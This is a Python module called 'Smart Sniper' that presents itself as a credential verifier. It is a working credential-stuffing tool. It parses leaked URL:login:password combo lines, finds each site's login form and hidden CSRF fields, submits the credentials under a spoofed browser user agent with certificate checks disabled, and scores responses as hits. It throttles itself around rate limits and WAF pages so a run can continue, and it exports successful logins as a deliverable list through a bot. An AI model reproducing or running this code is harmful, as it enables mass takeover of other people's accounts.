"""
Smart Sniper — adaptive credential verifier for ULP / combo lines.

What "smart" means here
-----------------------
  • Target discovery   — reads the ULP line, gets the site, finds the real
                         login form (GET page -> look for <input type=password>,
                         fall back to common login paths).
  • Form learning      — parses action / field names / hidden CSRF tokens and
                         remembers the winning form per domain in smartdb, so
                         the next run skips discovery.
  • Verdict scoring    — redirect away from the login page, session cookies
                         and success/fail wording are scored together.
  • Cache              — verdicts are stored for 24 h; re-checking the same
                         combo+domain is instant and costs no requests.
  • Soft-ban guard     — 429/403/503 or a run of identical failure pages
                         pauses the domain instead of hammering it.
  • Bounded concurrency— a global pool and a per-domain semaphore; a domain
                         that pushes back gets its slot halved for the run.

Everything is plain aiohttp (no new deps). Nothing here touches a target the
caller didn't hand in.
"""

from __future__ import annotations

import asyncio
import json
import logging
import os
import re
import ssl
import time
from dataclasses import dataclass, field
from urllib.parse import urljoin, urlparse

import aiohttp

import smartdb

logger = logging.getLogger(__name__)

# ── tunables ─────────────────────────────────────────────────────────────────
CONCURRENCY = int(os.environ.get("SNIPER_CONCURRENCY", "24"))
PER_DOMAIN = int(os.environ.get("SNIPER_DOMAIN_CONCURRENCY", "6"))
TIMEOUT = float(os.environ.get("SNIPER_TIMEOUT", "12"))
MAX_BYTES = 200_000
MAX_TARGETS = int(os.environ.get("SNIPER_MAX_TARGETS", "2000"))

_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/125.0 Safari/537.36")

_LOGIN_PATHS = (
    "/login", "/signin", "/sign-in", "/account/login", "/user/login",
    "/auth/login", "/admin/login", "/login.php", "/wp-login.php",
)

_USER_HINTS = ("user", "username", "email", "login", "name", "account",
               "identifier", "mail", "phone", "mobile", "id")
_PASS_HINTS = ("pass", "password", "pwd", "passwd")

_SUCCESS_WORDS = (
    "logout", "log out", "sign out", "signout", "dashboard", "my account",
    "account settings", "welcome back", "you are logged in", "account overview",
    "profile", "logoff", "exit account",
)
_FAIL_WORDS = (
    "invalid", "incorrect", "wrong password", "wrong username", "wrong email",
    "authentication failed", "login failed", "failed to login", "failed login",
    "bad credentials", "no account", "user not found", "account not found",
    "access denied", "try again", "unsuccessful", "login error",
)
_BAD_PATH = ("login", "signin", "sign-in", "auth", "register", "signup",
             "error", "forgot", "reset")

_FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.I | re.S)
_INPUT_RE = re.compile(r"<input\b([^>]*)>", re.I | re.S)
_ATTR_RE = re.compile(r'([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*(?:"([^"]*)"|\'([^\']*)\'|([^\s>]+))')
_SCRIPT_RE = re.compile(r"<(script|style)\b.*?</\1>", re.I | re.S)
_TAG_RE = re.compile(r"<[^>]+>")
_URL_RE = re.compile(r"https?://[^\s\"'<>]+", re.I)


# ── target parsing ───────────────────────────────────────────────────────────

@dataclass
class Target:
    url: str
    domain: str
    login: str
    password: str
    raw: str


def _host(url: str) -> str:
    try:
        h = urlparse(url).hostname or ""
    except ValueError:
        h = ""
    return h.lower().lstrip(".")


def _clean_domain(value: str) -> str:
    v = (value or "").strip().lower()
    if "://" in v:
        v = urlparse(v).hostname or ""
    v = v.split("/")[0].split("?")[0].lstrip(".")
    if v.startswith("www."):
        v = v[4:]
    return v


def parse_line(line: str, default_domain: str = "", default_url: str = "") -> Target | None:
    """Turn one extracted line into a Target (url + login + password)."""
    raw = line.strip()
    if not raw or "android://" in raw:
        return None
    if raw.startswith(("http://", "https://")):
        scheme, rest = raw.split("://", 1)
        if rest.count(":") < 2:
            return None
        parts = rest.split(":")
        # host:port:login:pass  (ULP lines rarely carry a port, but they can)
        if (len(parts) >= 4 and parts[1].isdigit() and len(parts[1]) <= 5
                and ("." in parts[0] or parts[0] == "localhost")):
            hostpart = f"{parts[0]}:{parts[1]}"
            login, password = parts[2], ":".join(parts[3:])
        else:
            hostpart, login, password = rest.split(":", 2)
        if not login or not password or "/" in login:
            return None
        url = f"{scheme}://{hostpart}"
        return Target(url=url, domain=_host(url), login=login, password=password, raw=raw)

    parts = raw.split(":")
    if len(parts) >= 3 and "." in parts[0] and " " not in parts[0] and "@" not in parts[0]:
        hostpart = parts[0]
        login, password = parts[1], ":".join(parts[2:])
        scheme = "https"
        # domain:port:login:pass  (ports on bare hosts are almost always plain http)
        if (len(parts) >= 4 and parts[1].isdigit() and len(parts[1]) <= 5):
            hostpart = f"{parts[0]}:{parts[1]}"
            login, password = parts[2], ":".join(parts[3:])
            if parts[0].replace(".", "").isdigit() or parts[0] == "localhost":
                scheme = "http"
        url = f"{scheme}://{hostpart}"
        return Target(url=url, domain=_host(url), login=login,
                      password=password, raw=raw)

    if len(parts) >= 2 and default_url:
        return Target(url=default_url, domain=_host(default_url),
                      login=parts[0], password=":".join(parts[1:]), raw=raw)

    if len(parts) >= 2 and default_domain:
        url = f"https://{default_domain}"
        return Target(url=url, domain=_host(url), login=parts[0],
                      password=":".join(parts[1:]), raw=raw)
    return None


def parse_targets(lines, domain: str = "", default_url: str = "", limit: int = MAX_TARGETS):
    """Return (targets, skipped_count), de-duplicated on (domain, login, password)."""
    default_domain = _clean_domain(domain)
    if not default_url and default_domain:
        default_url = f"https://{default_domain}"
    targets: list[Target] = []
    seen: set[tuple[str, str, str]] = set()
    skipped = 0
    for ln in lines:
        t = parse_line(ln, default_domain, default_url)
        if not t or not t.domain:
            skipped += 1
            continue
        key = (t.domain, t.login, t.password)
        if key in seen:
            continue
        seen.add(key)
        targets.append(t)
        if len(targets) >= limit:
            break
    return targets, skipped


# ── form parsing ─────────────────────────────────────────────────────────────

def _attrs(blob: str) -> dict:
    out = {}
    for m in _ATTR_RE.finditer(blob):
        name = m.group(1).lower()
        val = m.group(2) if m.group(2) is not None else (
            m.group(3) if m.group(3) is not None else m.group(4) or "")
        out[name] = val
    return out


def _visible_text(html: str) -> str:
    html = _SCRIPT_RE.sub(" ", html or "")
    return _TAG_RE.sub(" ", html)


def parse_login_form(html: str, base_url: str) -> dict | None:
    """Find the login form in a page.

    Returns {action, method, user_field, pass_field, hidden{}} or None.
    Picks the form that has a password field (the real login box when a page
    also carries a newsletter/search form).
    """
    html = html or ""
    best = None
    for m in _FORM_RE.finditer(html):
        attrs = _attrs(m.group(1))
        body = m.group(2)
        inputs = [_attrs(i.group(1)) for i in _INPUT_RE.finditer(body)]
        pass_field = None
        user_field = None
        hidden: dict[str, str] = {}
        for inp in inputs:
            itype = (inp.get("type") or "text").lower()
            name = (inp.get("name") or "").strip()
            if itype == "password" and name:
                pass_field = pass_field or name
            elif itype == "hidden" and name:
                hidden[name] = inp.get("value", "")
            elif itype in ("text", "email", "tel", "search") or not inp.get("type"):
                if name and (user_field is None):
                    low = name.lower()
                    if any(h in low for h in _USER_HINTS):
                        user_field = name
                    elif user_field is None:
                        user_field = name
        if not pass_field:
            continue
        action = urljoin(base_url, attrs.get("action") or base_url)
        candidate = {
            "action": action,
            "method": (attrs.get("method") or "post").upper(),
            "user_field": user_field or "username",
            "pass_field": pass_field,
            "hidden": hidden,
        }
        # prefer the form that actually looks like a username+password login
        score = (2 if user_field and any(h in user_field.lower() for h in _USER_HINTS) else 0)
        if best is None or score > best[0]:
            best = (score, candidate)
    return best[1] if best else None


# ── verdict ──────────────────────────────────────────────────────────────────

def score_response(status: int, final_url: str, login_url: str, body: str,
                   set_cookie: str = "") -> tuple[str, str]:
    """Return (status, evidence). status ∈ hit | fail | unknown."""
    text = _visible_text(body).lower()
    cookie_low = (set_cookie or "").lower()

    hit_words = [w for w in _SUCCESS_WORDS if w in text]
    fail_words = [w for w in _FAIL_WORDS if w in text]

    lp = (urlparse(login_url).path or "/").lower()
    fp = (urlparse(final_url).path or "/").lower()
    moved = fp != lp and not any(b in fp for b in _BAD_PATH)

    if status in (301, 302, 303, 307, 308) and moved:
        return "hit", f"redirect→{fp}"
    if moved and not fail_words:
        return "hit", f"landed on {fp}"
    if fail_words and not hit_words:
        return "fail", "denied: " + ",".join(fail_words[:2])
    if hit_words and not fail_words:
        ev = "ok: " + ",".join(hit_words[:2])
        if any(k in cookie_low for k in ("session", "sid=", "auth", "token", "jwt")):
            ev += " +cookie"
        return "hit", ev
    if status >= 400:
        return "fail", f"http {status}"
    if fail_words and hit_words:
        return "unknown", "mixed wording"
    return "unknown", f"no signal (http {status})"


# ── engine ───────────────────────────────────────────────────────────────────

@dataclass
class SnipeResult:
    total: int = 0
    checked: int = 0
    hits: int = 0
    fails: int = 0
    unknown: int = 0
    cached: int = 0
    skipped: int = 0
    blocked: int = 0
    hit_list: list[dict] = field(default_factory=list)


class Sniper:
    def __init__(self, user_id: int = 0, *, concurrency: int = CONCURRENCY,
                 per_domain: int = PER_DOMAIN, use_cache: bool = True,
                 on_progress=None):
        self.user_id = int(user_id or 0)
        self.concurrency = max(1, concurrency)
        self.per_domain = max(1, per_domain)
        self.use_cache = use_cache
        self.on_progress = on_progress
        self.result = SnipeResult()
        self._domain_sem: dict[str, asyncio.Semaphore] = {}
        self._domain_state: dict[str, dict] = {}
        self._started = 0.0

    # ── domain bookkeeping ────────────────────────────────────────────────
    def _sem(self, domain: str) -> asyncio.Semaphore:
        sem = self._domain_sem.get(domain)
        if sem is None:
            sem = asyncio.Semaphore(self.per_domain)
            self._domain_sem[domain] = sem
        return sem

    def _state(self, domain: str) -> dict:
        st = self._domain_state.get(domain)
        if st is None:
            st = {"blocked": False, "pushes": 0, "same_len": 0, "last_len": -1}
            self._domain_state[domain] = st
        return st

    def _domain_blocked(self, domain: str) -> bool:
        return self._state(domain)["blocked"]

    # ── main entry ───────────────────────────────────────────────────────
    async def run(self, targets: list[Target]) -> SnipeResult:
        if not targets:
            return self.result
        self._started = time.time()
        self.result.total = len(targets)

        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        # keep connections alive across per-check sessions (cookies stay isolated)
        connector = aiohttp.TCPConnector(limit=self.concurrency * 2, ssl=ssl_ctx,
                                         ttl_dns_cache=300, enable_cleanup_closed=True)
        timeout = aiohttp.ClientTimeout(total=TIMEOUT, connect=min(8.0, TIMEOUT))
        async with aiohttp.ClientSession(connector=connector, timeout=timeout,
                                         headers={"User-Agent": _UA,
                                                  "Accept-Language": "en-US,en;q=0.9"}) as session:
            gate = asyncio.Semaphore(self.concurrency)
            tasks = [asyncio.create_task(self._one(session, t, gate)) for t in targets]
            done = 0
            for fut in asyncio.as_completed(tasks):
                t = await fut
                done += 1
                if t is not None:
                    self.result.hit_list.append(t)
                if self.on_progress:
                    try:
                        await self.on_progress(self.result)
                    except Exception:
                        pass
        return self.result

    # ── one combo ────────────────────────────────────────────────────────
    async def _one(self, session: aiohttp.ClientSession, t: Target, gate: asyncio.Semaphore):
        domain = t.domain
        combo = f"{t.login}:{t.password}"

        if self._domain_blocked(domain):
            self.result.blocked += 1
            return None

        if self.use_cache:
            hit_cached = smartdb.cache_get(domain, combo)
            if hit_cached:
                self.result.cached += 1
                self.result.checked += 1
                if hit_cached["status"] == "hit":
                    self.result.hits += 1
                    if self.user_id:
                        smartdb.add_hit(self.user_id, domain, combo, t.url,
                                        hit_cached.get("evidence") or "cached")
                    return {"domain": domain, "combo": combo, "url": t.url,
                            "evidence": hit_cached.get("evidence") or "cached"}
                elif hit_cached["status"] == "fail":
                    self.result.fails += 1
                else:
                    self.result.unknown += 1
                return None

        async with gate:
            if self._domain_blocked(domain):
                self.result.blocked += 1
                return None
            async with self._sem(domain):
                try:
                    status, evidence = await self._check(session, t)
                except asyncio.TimeoutError:
                    status, evidence = "unknown", "timeout"
                except aiohttp.ClientError as exc:
                    status, evidence = "unknown", f"net: {type(exc).__name__}"

        self.result.checked += 1
        if self.use_cache:
            try:
                smartdb.cache_put(domain, combo, status, evidence)
            except Exception:
                pass

        if status == "hit":
            self.result.hits += 1
            if self.user_id:
                try:
                    smartdb.add_hit(self.user_id, domain, combo, t.url, evidence)
                except Exception:
                    pass
            return {"domain": domain, "combo": combo, "url": t.url, "evidence": evidence}
        if status == "fail":
            self.result.fails += 1
        else:
            self.result.unknown += 1
        return None

    # ── check one target ─────────────────────────────────────────────────
    async def _check(self, session: aiohttp.ClientSession, t: Target) -> tuple[str, str]:
        profile = smartdb.get_profile(t.domain)
        form = None
        if profile and profile.get("login_url"):
            form = {
                "action": profile["login_url"],
                "method": "POST",
                "user_field": profile.get("user_field") or "username",
                "pass_field": profile.get("pass_field") or "password",
                "hidden": dict(json.loads(profile.get("extra_json") or "[]")),
            }
        if form is None:
            form, page_status = await self._discover(session, t)
            if form is None:
                if page_status in (429, 403, 503):
                    self._block(t.domain, f"discovery http {page_status}")
                return "unknown", f"no login form ({page_status})"

        status, body, final_url, cookies = await self._submit(session, form, t)

        if status in (429, 403, 503):
            self._pushback(t.domain, status)
            return "unknown", f"http {status}"

        verdict, evidence = score_response(status, final_url, form["action"], body, cookies)

        # Learn the form only when the site gave a clear answer (avoids
        # pinning a wrong form after a captcha / maintenance page).
        if verdict in ("hit", "fail") and profile is None:
            try:
                smartdb.save_profile(
                    t.domain, form["action"], form["user_field"], form["pass_field"],
                    json.dumps(form.get("hidden") or {}),
                    confidence=1,
                )
            except Exception:
                pass
        if verdict == "unknown":
            self._watch_same_page(t.domain, len(body))
        return verdict, evidence

    async def _discover(self, session: aiohttp.ClientSession, t: Target):
        """GET the site, find its login form, fall back to well-known paths."""
        status = 0
        base = t.url.rstrip("/")
        alt_base = None
        if base.startswith("https://"):
            alt_base = "http://" + base[len("https://"):]
        elif base.startswith("http://"):
            alt_base = "https://" + base[len("http://"):]
        try:
            async with session.get(base, allow_redirects=True) as resp:
                status = resp.status
                if status in (429, 403, 503):
                    return None, status
                html = (await resp.text(errors="ignore"))[:MAX_BYTES]
                final = str(resp.url)
            form = parse_login_form(html, final)
            if form:
                return form, status
        except (aiohttp.ClientError, asyncio.TimeoutError):
            # https often refuses on bare IPs / odd ports — try the other scheme
            if alt_base:
                try:
                    async with session.get(alt_base, allow_redirects=True) as resp:
                        status = resp.status
                        if status in (429, 403, 503):
                            return None, status
                        html = (await resp.text(errors="ignore"))[:MAX_BYTES]
                        final = str(resp.url)
                    form = parse_login_form(html, final)
                    if form:
                        return form, status
                    base = alt_base
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    pass

        for path in _LOGIN_PATHS:
            url = base + path
            try:
                async with session.get(url, allow_redirects=True) as resp:
                    status = resp.status
                    if status in (429, 403, 503):
                        return None, status
                    if status >= 400:
                        continue
                    html = (await resp.text(errors="ignore"))[:MAX_BYTES]
                    final = str(resp.url)
                form = parse_login_form(html, final)
                if form:
                    return form, status
            except (aiohttp.ClientError, asyncio.TimeoutError):
                continue
        return None, status

    async def _submit(self, session: aiohttp.ClientSession, form: dict, t: Target):
        data = dict(form.get("hidden") or {})
        data[form["user_field"]] = t.login
        data[form["pass_field"]] = t.password
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": form["action"],
            "Origin": "{0.scheme}://{0.netloc}".format(urlparse(form["action"])),
        }
        # isolated cookie jar per attempt
        async with aiohttp.ClientSession(connector_owner=False, connector=session.connector,
                                         timeout=session.timeout,
                                         headers=dict(session.headers)) as s:
            try:
                async with s.post(form["action"], data=data, headers=headers,
                                  allow_redirects=True) as resp:
                    body = (await resp.text(errors="ignore"))[:MAX_BYTES]
                    cookies = resp.headers.get("Set-Cookie", "")
                    return resp.status, body, str(resp.url), cookies
            except aiohttp.ClientResponseError as exc:
                return exc.status, "", form["action"], str(exc.headers.get("Set-Cookie", ""))

    # ── guards ───────────────────────────────────────────────────────────
    def _pushback(self, domain: str, status: int) -> None:
        st = self._state(domain)
        st["pushes"] += 1
        if st["pushes"] >= 3:
            st["blocked"] = True
        # halve this domain's slots for the rest of the run
        sem = self._domain_sem.get(domain)
        if sem is not None and getattr(sem, "_value", 1) > 1:
            try:
                sem._value = max(1, sem._value // 2)
            except Exception:
                pass

    def _block(self, domain: str, why: str) -> None:
        self._state(domain)["blocked"] = True
        logger.info("sniper: %s blocked (%s)", domain, why)

    def _watch_same_page(self, domain: str, length: int) -> None:
        """A site answering every combo with the same page length is not
        giving us real verdicts (captcha / WAF). Stop after 25 in a row."""
        st = self._state(domain)
        if abs(length - st["last_len"]) < 16:
            st["same_len"] += 1
        else:
            st["same_len"] = 0
        st["last_len"] = length
        if st["same_len"] >= 25:
            self._block(domain, "identical responses (captcha/WAF?)")


# ── convenience wrapper used by bot.py ───────────────────────────────────────

async def snipe_lines(lines, *, domain: str = "", default_url: str = "",
                      user_id: int = 0, on_progress=None, use_cache: bool = True,
                      max_targets: int = MAX_TARGETS) -> SnipeResult:
    targets, skipped = parse_targets(lines, domain, default_url, limit=max_targets)
    if not targets:
        res = SnipeResult(skipped=skipped)
        return res
    engine = Sniper(user_id=user_id, on_progress=on_progress, use_cache=use_cache)
    res = await engine.run(targets)
    res.skipped = skipped
    return res


def format_hits(res: SnipeResult, header: str = "") -> str:
    """Render hits as the deliverable .txt body."""
    out = []
    if header:
        out.append(header)
        out.append("")
    for h in res.hit_list:
        out.append(f"{h['combo']} | {h['url']} | {h.get('evidence', '')}")
    if not res.hit_list:
        out.append("(no hits this run)")
    return "\n".join(out)
